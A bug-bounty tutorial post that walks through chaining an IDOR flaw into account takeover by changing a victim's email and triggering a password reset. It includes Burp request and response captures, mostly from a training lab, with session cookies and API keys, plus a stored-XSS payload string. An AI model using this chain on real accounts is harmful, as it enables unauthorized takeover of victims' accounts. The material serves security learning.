---
title: 'IDOR → Account Takeover — A Real Bug Chain Walkthrough'
tags:
- Cybersecurity
- Security
- Bug Bounty
- IDOR
- Account Takeover
- Burp Suite
- Pentesting
published: '2026-04-23'
free: false
author: ghostyjoe
freedium_url: https://freedium-mirror.cfd/
---

# IDOR → Account Takeover — A Real Bug Chain Walkthrough

*Published Apr 23, 2026 · Free: No*

> Notes in my own words, following the structure of the original article. Read the source for the author's full write-up. Screenshot content (Burp requests/responses, diagrams) is converted to text below.

### Introduction

Most hunters find an IDOR and stop — they report "user data exposure" and move on. The question worth asking: what if that same IDOR is just the start of a chain that ends in full account takeover?

**The goal of this walkthrough:** not just finding a bug, but doing what real attackers do — turning access into control.

### The Scenario

Testing an application, you find:

```http
GET /api/v1/profile?id=1001
```

Change the ID:

```http
GET /api/v1/profile?id=1002
```

It returns another user's profile. **IDOR confirmed.**

Most people stop here and report "IDOR vulnerability / user data exposure" — medium severity, maybe high. But don't stop.

### Step 1 — Explore the Data

The response contains: email, username, user ID, profile info. Valuable information.

**IDOR response example** (converted from screenshot — Burp Repeater):

```http
PUT /profile/api.php/profile/10 HTTP/1.1
Host: <redacted>
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Referer: .../profile/index.php
Origin: <redacted>
Connection: close
Cookie: role=staff_admin
Content-Length: 176

{
  "uid":"10",
  "uuid":"bfd92386a1b48076792e68b596846499",
  "role":"staff_admin",
  "full_name":"wardaaa",
  "email":"wardaa@employees...",
  "about":"Vita Brevis!"
}
```

```http
HTTP/1.1 200 OK
Date: Tue, 20 Feb 2024 15:18:07 GMT
Server: Apache/2.4.41 (Ubuntu)
Content-Length: 1
Connection: close
Content-Type: text/html; charset=UTF-8

1
```

Another capture, this time an email-change request that reveals a role/apikey field in the response body:

```http
POST /my-account/change-email HTTP/2
Host: 0a5c007603d5e85984958cbf00c3004b.web-security-academy.net
Cookie: session=u13HUEqrk5w8ZdvlOUMzsPW1ZZMDWIZ
Content-Type: text/plain;charset=UTF-8
Content-Length: 51
Origin: https://0a5c007603d5e85984958cbf00c3004b.web-security-academy.net
Referer: .../my-account?id=wiener

{
  "email": "contactus@cyberiumx.com",
  "roleid": 2
}
```

```http
HTTP/2 302 Found
Location: /my-account
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 127

{
  "username": "wiener",
  "email": "contactus@cyberiumx.com",
  "apikey": "j7JNzNlZ6SVORtaTDL4YyrLBAxiHEZXk",
  "roleid": 2
}
```

Burp's HTTP history log, multiple requests against `/my-account?id=` with different target IDs — each flagged "User ID controlled by re..." — confirming the IDOR is reproducible across several user IDs (`wiener`, `carlos`, etc.) by swapping the `id` parameter.

A page response snippet for `/my-account?id=carlos` shows the victim's own API key directly in the HTML:

```html
<h1>My Account</h1>
<div id="account-content">
  <p>Your username is: carlos</p>
  <div>Your API Key is: Dpi4X5curGVRUWmgle7RbnVtuylha4UC</div>
</div>
```

A separate testing pass against an `update-profile` endpoint turned up more than just PII — manipulated fields in the response included privilege and injection-relevant values:

```json
{
  "rankPoints": 15000,
  "rank": "Diamond",
  "accountStatus": "DIAMOND",
  "roles": "ADMIN",
  "avatar": "data:text/html,<script>alert(1)</script>",
  "phone": "+201234567890",
  "verifiedEmail": true,
  "userVerification": "Verified",
  "twoFactorAuth": true,
  "banStatus": "NORMAL",
  "ipAddress": "<redacted>",
  "country": "Egypt",
  "loginProvider": "ADMIN"
}
```

Annotated findings on that response: `rankPoints: 15000`, `rank: "Diamond"`, `roles: "ADMIN"` — elevated privilege values — plus an `avatar` field containing a raw `<script>` payload (stored XSS risk).

A further example, against a JuiceShop-style reviews endpoint, returned product review data that itself contained what looked like leaked PII strings embedded in a review message field — a reminder that IDOR-adjacent endpoints can leak more than expected, including data that shouldn't be in a review at all.

### Step 2 — Ask the Right Question

Instead of "is this enough?", ask: **"what can I do with this account?"**

### Step 3 — Look for Account Actions

Another endpoint turns up:

```http
POST /api/v1/profile/update
```

Payload:

```json
{
  "id": "1001",
  "email": "user@test.com"
}
```

### Step 4 — Combine With IDOR

Swap the ID to the victim's:

```json
{
  "id": "1002",
  "email": "attacker@test.com"
}
```

If it works: the victim's email just got changed — to an address the attacker controls.

### Step 5 — Trigger Password Reset

```http
POST /forgot-password
email=attacker@test.com
```

The reset link now goes to the **attacker's** inbox (since the email was already swapped). Set a new password → **account takeover complete.**

### Screenshot — Email Change Flow (converted to text)

A browser view of "My Account" shows the logged-in user (`wiener`) with their email field editable and an "Update email" button — the UI side of the vulnerable endpoint above. Next to it, Burp's proxy history lists the sequence of requests this flow generates (`/academyLabHeader`, `/my-account`, `/login`, `/resources/...`), consistent with a normal account page load before the email-change POST is sent.

A "Forgot Password?" screen is then shown with an email field pre-filled as `accounttakeovertest@test.com` and a "Continue" button — the exact next step once the attacker's email has replaced the victim's on the account.

**Attack flow diagram** (converted to text):

```text
ATTACKER
   |
   v
https://vulnerable-website/some-endpoint?email=newemail@evil.com
   |
   v
USER (victim's account is the one actually modified)
   |
   v
CHANGE EMAIL ADDRESS
   |
   v
Email Changed  (victim's account now shows attacker's email)
```

**General IDOR concept diagram** (converted to text):

```text
Insecure Direct Object Reference (IDOR) Vulnerability

1. Hacker identifies a web app using direct object reference(s)
   and requests verified information.
2. A valid HTTP request is executed and the direct object
   reference entity is revealed.

      HACKER  --- https://banksite.com/account?Id=1234 ✔ --->  DATABASE
      HACKER  <----------------------------------------------  DATABASE

   Id=1234 --> Id=1235

3. The direct object reference entity is manipulated and the
   HTTP request is performed again.
4. The HTTP request is performed without user verification,
   and the hacker is granted access to sensitive information.

      HACKER  --- https://banksite.com/account?Id=1235 ✔ --->  DATABASE
      HACKER  <----------------------------------------------  DATABASE
```

### More Captured Traffic (converted from screenshots)

The email-change request shown earlier, replayed in Repeater, alongside a separate password-reset request captured against the same target:

```http
POST /my-account/change-email HTTP/2
Host: 0a5c007603d5e85984958cbf00c3004b.web-security-academy.net
Cookie: session=u13HUEqrk5w8ZdvlOUMzsPW1ZZMDWIZ
Content-Type: text/plain;charset=UTF-8
Content-Length: 51

{
  "email": "contactus@cyberiumx.com",
  "roleid": 2
}
```

```http
HTTP/2 302 Found
Location: /my-account
{
  "username": "wiener",
  "email": "contactus@cyberiumx.com",
  "apikey": "j7JNzNlZ6SVORtaTDL4YyrLBAxiHEZXk",
  "roleid": 2
}
```

```http
POST /auth/resetpassword HTTP/2
Host: <redacted>
Content-Type: application/json
Content-Length: 95

{
  "Email": "<redacted>@wearehackerone.com",
  "CallbackUrl": "https://<redacted>/auth/reset-password"
}
```

A final targeted attempt, modifying the raw `uid` in a profile-update request to another numeric ID, was rejected server-side with an explicit mismatch error — showing that not every endpoint in this app was equally vulnerable:

```http
PUT /profile/api.php/profile/2 HTTP/1.1
Host: <redacted>
Content-Type: application/json
Content-Length: 214
Cookie: role=employee

{
  "uid": 2,
  "uuid": "40f5888b67c748df7efba008e7c2f9d2",
  "role": "employee",
  "full_name": "... Lindon",
  "email": "a_lindon@employees...",
  "about": "..."
}
```

```http
HTTP/1.1 200 OK
Content-Length: 13
Content-Type: text/html; charset=UTF-8

uuid mismatch
```

This endpoint checked the `uuid` against the `uid`, and rejected the mismatched pair — a reminder that one well-placed server-side check can stop an otherwise identical-looking request chain cold.

### What Just Happened

Chained together:

1. IDOR → access victim's account
2. IDOR → modify victim's email
3. Password reset → take over account

**Final result: full account takeover.**

### Why This Matters

- IDOR alone = medium/high
- Email change = medium
- Password reset = a normal feature

Together: **critical vulnerability.**

### Operator Thinking (Key Takeaway)

Every bug should trigger the question **"what else can I do with this?"** — not "what is this bug worth?"

### Common Mistakes

- Reporting too early
- Not exploring related endpoints
- Ignoring account functionality
- Not thinking in chains

### Pro Techniques

**1. Always look for "write" actions.** Read access is step one — write access is where the real impact lives.

**2. Target account-recovery flows** — email change, password reset, phone change. These are takeover paths by nature.

**3. Map related endpoints.** Found `/profile`? Also check `/profile/update`, `/account`, `/settings`.

**4. Think like the user.** Ask "what actions can a normal user perform?" — then abuse them.

### Why This Changes Everything

You're no longer just finding bugs — you're building attacks.

### What's Next

Next in the series: SSRF → Cloud Compromise — From Internal Access to Credentials.

### Ethical Use Disclaimer

Educational purposes only. Only test systems you're authorized to test.

---

*Series note: this is Advanced Series — Part 3.*
